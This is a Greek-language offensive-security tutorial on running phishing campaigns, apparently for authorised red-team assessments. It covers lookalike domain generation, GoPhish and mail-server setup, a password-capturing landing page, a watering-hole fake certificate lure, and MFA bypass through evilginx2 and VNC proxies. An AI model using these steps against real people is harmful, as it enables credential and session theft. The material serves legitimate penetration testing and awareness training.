# <span class="translation-source-anchor" id="phishing-methodology"></span>Μεθοδολογία ηλεκτρονικού ψαρέματος

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Μεθοδολογία

1. Αναγνώριση του θύματος
   1. Επιλέξτε τον **τομέα του θύματος**.
   2. Κάντε βασική αναγνώριση ιστού, **αναζητώντας πύλες σύνδεσης** που χρησιμοποιεί το θύμα και **αποφασίστε** ποια θα **μιμηθείτε**.
   3. Χρησιμοποιήστε **OSINT** για να **βρείτε διευθύνσεις email**.
2. Προετοιμάστε το περιβάλλον
   1. **Αγοράστε τον τομέα** που θα χρησιμοποιήσετε για την αξιολόγηση ηλεκτρονικού ψαρέματος
   2. **Διαμορφώστε τις σχετικές εγγραφές** της υπηρεσίας email (SPF, DMARC, DKIM, rDNS)
   3. Διαμορφώστε το VPS με **gophish**
3. Προετοιμάστε την καμπάνια
   1. Προετοιμάστε το **πρότυπο email**
   2. Προετοιμάστε την **ιστοσελίδα** για την υποκλοπή διαπιστευτηρίων
4. Ξεκινήστε την καμπάνια!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Δημιουργήστε παρόμοια ονόματα τομέων ή αγοράστε έναν αξιόπιστο τομέα

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Τεχνικές παραλλαγής ονομάτων τομέων

- **Λέξη-κλειδί**: Το όνομα τομέα **περιέχει** μια σημαντική **λέξη-κλειδί** του αρχικού τομέα (π.χ. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Υποτομέας με παύλα**: Αντικαταστήστε την **τελεία με παύλα** σε έναν υποτομέα (π.χ. www-zelster.com).
- **Νέος TLD**: Ο ίδιος τομέας με έναν **νέο TLD** (π.χ. zelster.org)
- **Ομόγλυφο**: **Αντικαθιστά** ένα γράμμα στο όνομα τομέα με **γράμματα που μοιάζουν** (π.χ. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Μετάθεση:** **Αντιστρέφει δύο γράμματα** μέσα στο όνομα τομέα (π.χ. zelsetr.com).
- **Ενικός/πληθυντικός**: Προσθέτει ή αφαιρεί το «s» στο τέλος του ονόματος τομέα (π.χ. zeltsers.com).
- **Παράλειψη**: **Αφαιρεί ένα** από τα γράμματα του ονόματος τομέα (π.χ. zelser.com).
- **Επανάληψη:** **Επαναλαμβάνει ένα** από τα γράμματα του ονόματος τομέα (π.χ. zeltsser.com).
- **Αντικατάσταση**: Όπως οι ομογλυφίες, αλλά λιγότερο δυσδιάκριτη. Αντικαθιστά ένα από τα γράμματα στο όνομα τομέα, ίσως με ένα γράμμα που βρίσκεται κοντά στο αρχικό γράμμα στο πληκτρολόγιο (π.χ., zektser.com).
- **Υποτομέας**: Εισάγετε μια **τελεία** μέσα στο όνομα τομέα (π.χ., ze.lster.com).
- **Εισαγωγή**: **Εισάγει ένα γράμμα** στο όνομα τομέα (π.χ., zerltser.com).
- **Παράλειψη τελείας**: Προσθέστε το TLD στο όνομα τομέα (π.χ., zelstercom.com).

**Αυτόματα εργαλεία**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Ιστότοποι**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Αναστροφή bit

Υπάρχει **πιθανότητα ορισμένα bit που είναι αποθηκευμένα ή μεταδίδονται να αναστραφούν αυτόματα** λόγω διαφόρων παραγόντων, όπως οι ηλιακές εκλάμψεις, οι κοσμικές ακτίνες ή τα σφάλματα υλικού.

Όταν αυτή η έννοια **εφαρμόζεται σε αιτήματα DNS**, είναι πιθανό ο **τομέας που λαμβάνει ο διακομιστής DNS** να μην είναι ίδιος με τον τομέα που ζητήθηκε αρχικά.

Για παράδειγμα, η τροποποίηση ενός bit στον τομέα «windows.com» μπορεί να τον αλλάξει σε «windnws.com».

Οι εισβολείς μπορεί να **εκμεταλλευτούν αυτήν την πιθανότητα καταχωρίζοντας πολλούς τομείς με αναστροφή bit** , παρόμοιους με τον τομέα του θύματος. Σκοπός τους είναι να ανακατευθύνουν τους νόμιμους χρήστες στη δική τους υποδομή.

Για περισσότερες πληροφορίες, διαβάστε το [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Αγοράστε έναν αξιόπιστο τομέα

Μπορείτε να αναζητήσετε στο [https://www.expireddomains.net/](https://www.expireddomains.net) έναν ληγμένο τομέα που θα μπορούσατε να χρησιμοποιήσετε.\
Για να βεβαιωθείτε ότι ο ληγμένος τομέας που πρόκειται να αγοράσετε **έχει ήδη καλή SEO** , μπορείτε να ελέγξετε πώς κατηγοριοποιείται στα εξής:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Εντοπισμός διευθύνσεων email

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100% δωρεάν)
- [https://phonebook.cz/](https://phonebook.cz) (100% δωρεάν)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Για να **εντοπίσετε περισσότερες** έγκυρες διευθύνσεις email ή να **επαληθεύσετε όσες** έχετε ήδη εντοπίσει, μπορείτε να ελέγξετε αν μπορείτε να τις εντοπίσετε με επίθεση brute-force στους διακομιστές SMTP του θύματος. [Μάθετε εδώ πώς να επαληθεύετε/εντοπίζετε διευθύνσεις email](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Επιπλέον, μην ξεχνάτε ότι αν οι χρήστες χρησιμοποιούν **κάποια διαδικτυακή πύλη για να έχουν πρόσβαση στα email τους**, μπορείτε να ελέγξετε αν είναι ευάλωτη σε **επιθέσεις brute-force σε ονόματα χρήστη** και να εκμεταλλευτείτε την ευπάθεια, αν είναι δυνατό.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Ρύθμιση του GoPhish

### <span class="translation-source-anchor" id="installation"></span>Εγκατάσταση

Μπορείτε να το κατεβάσετε από το [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Κατεβάστε το και αποσυμπιέστε το μέσα στο `/opt/gophish` και εκτελέστε το `/opt/gophish/gophish`\
Στην έξοδο θα εμφανιστεί ένας κωδικός πρόσβασης για τον χρήστη admin στη θύρα 3333. Επομένως, αποκτήστε πρόσβαση σε αυτήν τη θύρα και χρησιμοποιήστε αυτά τα διαπιστευτήρια για να αλλάξετε τον κωδικό πρόσβασης του admin. Ίσως χρειαστεί να προωθήσετε αυτήν τη θύρα τοπικά μέσω σήραγγας:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Ρύθμιση παραμέτρων

**Ρύθμιση πιστοποιητικού TLS**

Πριν από αυτό το βήμα, θα πρέπει να έχετε **αγοράσει ήδη τον τομέα** που πρόκειται να χρησιμοποιήσετε, και αυτός πρέπει να **δείχνει** στη **διεύθυνση IP του VPS** όπου ρυθμίζετε το **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Ρύθμιση αλληλογραφίας**

Ξεκινήστε την εγκατάσταση: `apt-get install postfix`

Στη συνέχεια, προσθέστε τον τομέα στα ακόλουθα αρχεία:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Αλλάξτε επίσης αυτές τις μεταβλητές στο `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Τέλος, τροποποιήστε τα αρχεία **`/etc/hostname`** και **`/etc/mailname`** ώστε να περιέχουν το όνομα του τομέα σας και **επανεκκινήστε το VPS.**

Τώρα, δημιουργήστε μια **εγγραφή DNS A** του `mail.<domain>` που να δείχνει στη **διεύθυνση IP** του VPS και μια **εγγραφή DNS MX** που να δείχνει στο `mail.<domain>`

Τώρα, ας δοκιμάσουμε να στείλουμε ένα email:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Ρύθμιση του Gophish**

Σταματήστε την εκτέλεση του gophish και ας το ρυθμίσουμε.\
Τροποποιήστε το `/opt/gophish/config.json` ως εξής (προσέξτε τη χρήση του https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Ρύθμιση της υπηρεσίας gophish**

Για να δημιουργήσετε την υπηρεσία gophish, ώστε να εκκινείται αυτόματα και να μπορείτε να τη διαχειρίζεστε ως υπηρεσία, μπορείτε να δημιουργήσετε το αρχείο `/etc/init.d/gophish` με το ακόλουθο περιεχόμενο:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Ολοκληρώστε τη ρύθμιση της υπηρεσίας και ελέγξτε τη με:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Ρύθμιση διακομιστή αλληλογραφίας και τομέα

### <span class="translation-source-anchor" id="wait--be-legit"></span>Περιμένετε και φανείτε αξιόπιστοι

Όσο παλαιότερος είναι ένας τομέας, τόσο λιγότερο πιθανό είναι να χαρακτηριστεί ως ανεπιθύμητη αλληλογραφία. Επομένως, θα πρέπει να περιμένετε όσο το δυνατόν περισσότερο (τουλάχιστον 1 εβδομάδα) πριν από την αξιολόγηση ηλεκτρονικού ψαρέματος. Επιπλέον, αν δημιουργήσετε μια σελίδα για έναν τομέα με καλή φήμη, η φήμη που θα αποκτήσετε θα είναι καλύτερη.

Σημειώστε ότι, ακόμη κι αν πρέπει να περιμένετε μία εβδομάδα, μπορείτε να ολοκληρώσετε τώρα τη ρύθμιση όλων των στοιχείων.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Ρύθμιση εγγραφής Reverse DNS (rDNS)

Ορίστε μια εγγραφή rDNS (PTR) που αντιστοιχίζει τη διεύθυνση IP του VPS στο όνομα τομέα.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Εγγραφή Sender Policy Framework (SPF)

Πρέπει να **διαμορφώσετε μια εγγραφή SPF για τον νέο τομέα**. Αν δεν γνωρίζετε τι είναι μια εγγραφή SPF, [**διαβάστε αυτή τη σελίδα**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Μπορείτε να χρησιμοποιήσετε το [https://www.spfwizard.net/](https://www.spfwizard.net) για να δημιουργήσετε την πολιτική SPF (χρησιμοποιήστε την IP του διακομιστή VPS).

![Φόρμα SPF Wizard για τη δημιουργία εγγραφής SPF για έναν τομέα ηλεκτρονικού ψαρέματος](<../../images/image (1037).png>)

Αυτό είναι το περιεχόμενο που πρέπει να οριστεί σε μια εγγραφή TXT στον τομέα:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Εγγραφή Domain-based Message Authentication, Reporting & Conformance (DMARC)

Πρέπει να **διαμορφώσετε μια εγγραφή DMARC για τον νέο τομέα**. Αν δεν γνωρίζετε τι είναι μια εγγραφή DMARC, [**διαβάστε αυτή τη σελίδα**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Πρέπει να δημιουργήσετε μια νέα εγγραφή DNS TXT με όνομα κεντρικού υπολογιστή `_dmarc.<domain>` και το ακόλουθο περιεχόμενο:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Ταυτοποιημένη αλληλογραφία με κλειδιά τομέα (DKIM)

Πρέπει να **διαμορφώσετε το DKIM για τον νέο τομέα**. Αν δεν γνωρίζετε τι είναι μια εγγραφή DKIM, [**διαβάστε αυτή τη σελίδα**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Αυτό το σεμινάριο βασίζεται στο: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Πρέπει να συνενώσετε τις δύο τιμές B64 που δημιουργεί το κλειδί DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Δοκιμάστε τη βαθμολογία διαμόρφωσης του email σας

Μπορείτε να το κάνετε χρησιμοποιώντας το [https://www.mail-tester.com/](https://www.mail-tester.com)\
Απλώς μεταβείτε στη σελίδα και στείλτε ένα email στη διεύθυνση που σας δίνουν:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Μπορείτε επίσης να **ελέγξετε τη διαμόρφωση του email σας** στέλνοντας ένα email στο `check-auth@verifier.port25.com` και **διαβάζοντας την απάντηση** (για αυτό θα χρειαστεί να **ανοίξετε** τη θύρα **25** και να δείτε την απάντηση στο αρχείο _/var/mail/root_ αν στείλετε το email ως root).\
Ελέγξτε ότι περνάτε όλες τις δοκιμές:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Μπορείτε επίσης να στείλετε **ένα μήνυμα σε έναν λογαριασμό Gmail που ελέγχετε** και να ελέγξετε τις **κεφαλίδες του email** στα εισερχόμενα του Gmail σας· το `dkim=pass` θα πρέπει να εμφανίζεται στο πεδίο κεφαλίδας `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Αφαίρεση από τη μαύρη λίστα Spamhouse

Η σελίδα [www.mail-tester.com](https://www.mail-tester.com) μπορεί να σας ενημερώσει αν ο τομέας σας αποκλείεται από το Spamhouse. Μπορείτε να ζητήσετε την αφαίρεση του τομέα/IP σας στη διεύθυνση: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Αφαίρεση από τη μαύρη λίστα της Microsoft

​​Μπορείτε να ζητήσετε την αφαίρεση του τομέα/IP σας στη διεύθυνση [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Δημιουργία και εκκίνηση καμπάνιας GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Προφίλ αποστολής

- Ορίστε ένα **όνομα για την αναγνώριση** του προφίλ αποστολέα
- Αποφασίστε από ποιον λογαριασμό θα στείλετε τα email ηλεκτρονικού ψαρέματος. Προτάσεις: _noreply, support, servicedesk, salesforce..._
- Μπορείτε να αφήσετε κενά το όνομα χρήστη και τον κωδικό πρόσβασης, αλλά φροντίστε να επιλέξετε το Ignore Certificate Errors

![Δημιουργία και εκκίνηση καμπάνιας GoPhish - Προφίλ αποστολής: Μπορείτε να αφήσετε κενά το όνομα χρήστη και τον κωδικό πρόσβασης, αλλά φροντίστε να επιλέξετε το Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Συνιστάται να χρησιμοποιήσετε τη λειτουργία «**Send Test Email**» για να ελέγξετε ότι όλα λειτουργούν.\
> Θα συνιστούσα να **στείλετε τα δοκιμαστικά email σε διευθύνσεις 10min mail** , ώστε να αποφύγετε τον αποκλεισμό κατά τη διάρκεια των δοκιμών.

### <span class="translation-source-anchor" id="email-template"></span>Πρότυπο email

- Ορίστε ένα **όνομα για την αναγνώριση** του προτύπου
- Στη συνέχεια, γράψτε ένα **θέμα** (τίποτα περίεργο, απλώς κάτι που θα περιμένατε να διαβάσετε σε ένα συνηθισμένο email)
- Βεβαιωθείτε ότι έχετε επιλέξει το «**Add Tracking Image**»
- Γράψτε το **πρότυπο email** (μπορείτε να χρησιμοποιήσετε μεταβλητές όπως στο ακόλουθο παράδειγμα):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Σημειώστε ότι **για να αυξήσετε την αξιοπιστία του email**, συνιστάται να χρησιμοποιήσετε κάποια υπογραφή από email του πελάτη. Προτάσεις:

- Στείλτε ένα email σε μια **ανύπαρκτη διεύθυνση** και ελέγξτε αν η απάντηση περιλαμβάνει υπογραφή.
- Αναζητήστε **δημόσιες διευθύνσεις email** , όπως info@ex.com, press@ex.com ή public@ex.com, στείλτε τους ένα email και περιμένετε απάντηση.
- Δοκιμάστε να επικοινωνήσετε με κάποιο **έγκυρο email που εντοπίσατε** και περιμένετε απάντηση

![Προφίλ αποστολής - Πρότυπο email: Δοκιμάστε να επικοινωνήσετε με κάποιο έγκυρο email που εντοπίσατε και περιμένετε απάντηση](<../../images/image (80).png>)

> [!TIP]
> Το πρότυπο email σάς επιτρέπει επίσης να **επισυνάπτετε αρχεία προς αποστολή**. Αν θέλετε επίσης να υποκλέψετε προκλήσεις NTLM χρησιμοποιώντας ειδικά διαμορφωμένα αρχεία/έγγραφα, [διαβάστε αυτή τη σελίδα](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Σελίδα προορισμού

- Γράψτε ένα **όνομα**
- **Γράψτε τον κώδικα HTML** της ιστοσελίδας. Σημειώστε ότι μπορείτε να **εισαγάγετε** ιστοσελίδες.
- Επιλέξτε τα **Capture Submitted Data** και **Capture Passwords**
- Ορίστε μια **ανακατεύθυνση**

![Πρότυπο email - Σελίδα προορισμού: Επιλέξτε τα Capture Submitted Data και Capture Passwords](<../../images/image (826).png>)

> [!TIP]
> Συνήθως θα χρειαστεί να τροποποιήσετε τον κώδικα HTML της σελίδας και να κάνετε μερικές δοκιμές τοπικά (ίσως χρησιμοποιώντας κάποιον διακομιστή Apache) **μέχρι να μείνετε ικανοποιημένοι με τα αποτελέσματα.** Στη συνέχεια, γράψτε αυτόν τον κώδικα HTML στο πλαίσιο.\
> Σημειώστε ότι αν χρειάζεται να **χρησιμοποιήσετε στατικούς πόρους** για την HTML (ίσως κάποια αρχεία CSS και JS), μπορείτε να τους αποθηκεύσετε στο _**/opt/gophish/static/endpoint**_ και στη συνέχεια να έχετε πρόσβαση σε αυτούς από το _**/static/\<filename>**_

> [!TIP]
> Για την ανακατεύθυνση, θα μπορούσατε να **ανακατευθύνετε τους χρήστες στην επίσημη κύρια ιστοσελίδα** του στόχου ή, για παράδειγμα, να τους ανακατευθύνετε στο _/static/migration.html_ , να βάλετε έναν **τροχό φόρτωσης (**[**https://loading.io/**](https://loading.io)**) για 5 δευτερόλεπτα και μετά να υποδείξετε ότι η διαδικασία ολοκληρώθηκε με επιτυχία**.

### <span class="translation-source-anchor" id="users--groups"></span>Χρήστες και ομάδες

- Ορίστε ένα όνομα
- **Εισαγωγή των δεδομένων** (σημειώστε ότι για να χρησιμοποιήσετε το πρότυπο του παραδείγματος, χρειάζεστε το όνομα, το επώνυμο και τη διεύθυνση email κάθε χρήστη)

![Σελίδα προορισμού - Χρήστες και ομάδες: Εισαγωγή των δεδομένων (σημειώστε ότι για να χρησιμοποιήσετε το πρότυπο του παραδείγματος, χρειάζεστε το όνομα, το επώνυμο και τη διεύθυνση email κάθε χρήστη)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Καμπάνια

Τέλος, δημιουργήστε μια καμπάνια επιλέγοντας όνομα, πρότυπο email, σελίδα προορισμού, URL, προφίλ αποστολής και ομάδα. Σημειώστε ότι το URL θα είναι ο σύνδεσμος που θα σταλεί στα θύματα.

Σημειώστε ότι το **Προφίλ αποστολής σάς επιτρέπει να στείλετε δοκιμαστικό email, για να δείτε πώς θα φαίνεται το τελικό email ηλεκτρονικού «ψαρέματος»**:

![Χρήστες και ομάδες - Καμπάνια: Σημειώστε ότι το Προφίλ αποστολής σάς επιτρέπει να στείλετε δοκιμαστικό email, για να δείτε πώς θα φαίνεται το τελικό email ηλεκτρονικού «ψαρέματος»](<../../images/image (192).png>)

Μόλις είναι όλα έτοιμα, απλώς ξεκινήστε την καμπάνια!

## <span class="translation-source-anchor" id="website-cloning"></span>Κλωνοποίηση ιστοτόπου

Αν για οποιονδήποτε λόγο θέλετε να κλωνοποιήσετε τον ιστότοπο, δείτε την ακόλουθη σελίδα:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Παγίδα επισκευής πιστοποιητικού με πύλη C2 σε παραβιασμένο ιστότοπο

Ενσωματωμένη JavaScript σε νόμιμο ιστότοπο μπορεί να περιορίσει μια παγίδα τύπου watering hole σε επισκέπτες Windows και στον προορισμένο κεντρικό υπολογιστή και, στη συνέχεια, να ελέγξει ένα τελικό σημείο χειριστή πριν αντικαταστήσει τη σελίδα. Σε μία παρατηρημένη ροή, το `GET /image-check?t=<datetime>` επέτρεπε στον διακομιστή να επιλέγει επισκέπτες βάσει IP και γεωγραφικής τοποθεσίας: το **HTTP 200 διατηρούσε την πραγματική σελίδα**, ενώ η απουσία απόκρισης προκαλούσε την αντικατάστασή της από μια τοπικοποιημένη πλαστή προειδοποίηση πιστοποιητικού Chrome. Πρόκειται για αλλαγή σελίδας από την πλευρά του πελάτη, όχι για σφάλμα TLS του προγράμματος περιήγησης· ο κλάδος μη διαθεσιμότητας του C2 είναι η παγίδα, επομένως ένας αποτυχημένος έλεγχος δεν αφήνει τη σελίδα ανέπαφη.<sup>[[16]](#references)</sup>

Το κουμπί **Εγκατάσταση πιστοποιητικού** της προειδοποίησης έστελνε `POST /report-url` με JSON που περιείχε το `window.location.href` και ξεκινούσε τη λήψη ενός MSI. Το πρόγραμμα εγκατάστασης εξακολουθούσε να απαιτεί από τον χρήστη να το εκτελέσει. Μετά την εκτέλεση, η κερκόπορτα έστελνε `/register-ip`· ο διακομιστής μπορούσε τότε, σε επόμενες επισκέψεις σε αυτόν τον κεντρικό υπολογιστή, να επιστρέψει την απόκριση της κανονικής σελίδας. Τα τρία αιτήματα διακρίνουν την επιλογή επισκέπτη, το κλικ και την εκτέλεση· η απλή λήψη δεν αποδεικνύει ότι εκτελέστηκε το πρόγραμμα εγκατάστασης.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Έγγραφα και αρχεία με κερκόπορτα

Σε ορισμένες αξιολογήσεις ηλεκτρονικού «ψαρέματος» (κυρίως για ομάδες Red Team), θα θέλετε επίσης να **στείλετε αρχεία που περιέχουν κάποιου είδους κερκόπορτα** (ίσως ένα C2 ή απλώς κάτι που θα ενεργοποιήσει μια διαδικασία ελέγχου ταυτότητας).\
Δείτε την ακόλουθη σελίδα για ορισμένα παραδείγματα:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Παράκαμψη MFA μέσω phishing

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Μέσω διακομιστή μεσολάβησης MitM

Η προηγούμενη επίθεση είναι αρκετά έξυπνη, καθώς προσποιείστε ότι είστε ένας πραγματικός ιστότοπος και συλλέγετε τις πληροφορίες που εισάγει ο χρήστης. Δυστυχώς, αν ο χρήστης δεν εισαγάγει τον σωστό κωδικό πρόσβασης ή αν η εφαρμογή που πλαστογραφήσατε έχει ρυθμιστεί με 2FA, **αυτές οι πληροφορίες δεν θα σας επιτρέψουν να υποδυθείτε τον χρήστη που εξαπατήθηκε**.

Εδώ είναι χρήσιμα εργαλεία όπως το [**evilginx2**](https://github.com/kgretzky/evilginx2), το [**CredSniper**](https://github.com/ustayready/CredSniper) και το [**muraena**](https://github.com/muraenateam/muraena). Αυτό το εργαλείο σάς επιτρέπει να πραγματοποιήσετε μια επίθεση τύπου MitM. Βασικά, η επίθεση λειτουργεί ως εξής:

1. Πλαστογραφείτε τη **φόρμα σύνδεσης** της πραγματικής ιστοσελίδας.
2. Ο χρήστης **στέλνει** τα **διαπιστευτήριά** του στην ψεύτικη σελίδα σας και το εργαλείο τα στέλνει στην πραγματική ιστοσελίδα, **ελέγχοντας αν λειτουργούν**.
3. Αν ο λογαριασμός έχει ρυθμιστεί με **2FA**, η σελίδα MitM θα ζητήσει τον κωδικό και, μόλις τον **εισαγάγει ο χρήστης** , το εργαλείο θα τον στείλει στην πραγματική ιστοσελίδα.
4. Μόλις ο χρήστης πιστοποιηθεί, εσείς (ως επιτιθέμενος) θα έχετε **συλλέξει τα διαπιστευτήρια, τον κωδικό 2FA, το cookie και κάθε πληροφορία** από κάθε αλληλεπίδραση που πραγματοποιείται όσο το εργαλείο εκτελεί επίθεση MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Μέσω VNC

Τι θα γινόταν αν, αντί να **στείλετε το θύμα σε μια κακόβουλη σελίδα** που μοιάζει με την αρχική, το στέλνατε σε μια **συνεδρία VNC με ένα πρόγραμμα περιήγησης συνδεδεμένο στην πραγματική ιστοσελίδα**; Θα μπορείτε να βλέπετε τι κάνει, να υποκλέπτετε τον κωδικό πρόσβασης, το MFA που χρησιμοποιήθηκε, τα cookies...\
Μπορείτε να το κάνετε αυτό με το [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Εντοπίζοντας τον εντοπισμό

Προφανώς, ένας από τους καλύτερους τρόπους για να μάθετε αν σας έχουν εντοπίσει είναι να **αναζητήσετε τον τομέα σας σε λίστες αποκλεισμού**. Αν εμφανίζεται σε κάποια λίστα, αυτό σημαίνει ότι ο τομέας σας έχει κατά κάποιον τρόπο επισημανθεί ως ύποπτος.\
Ένας εύκολος τρόπος για να ελέγξετε αν ο τομέας σας εμφανίζεται σε κάποια λίστα αποκλεισμού είναι να χρησιμοποιήσετε το [https://malwareworld.com/](https://malwareworld.com)

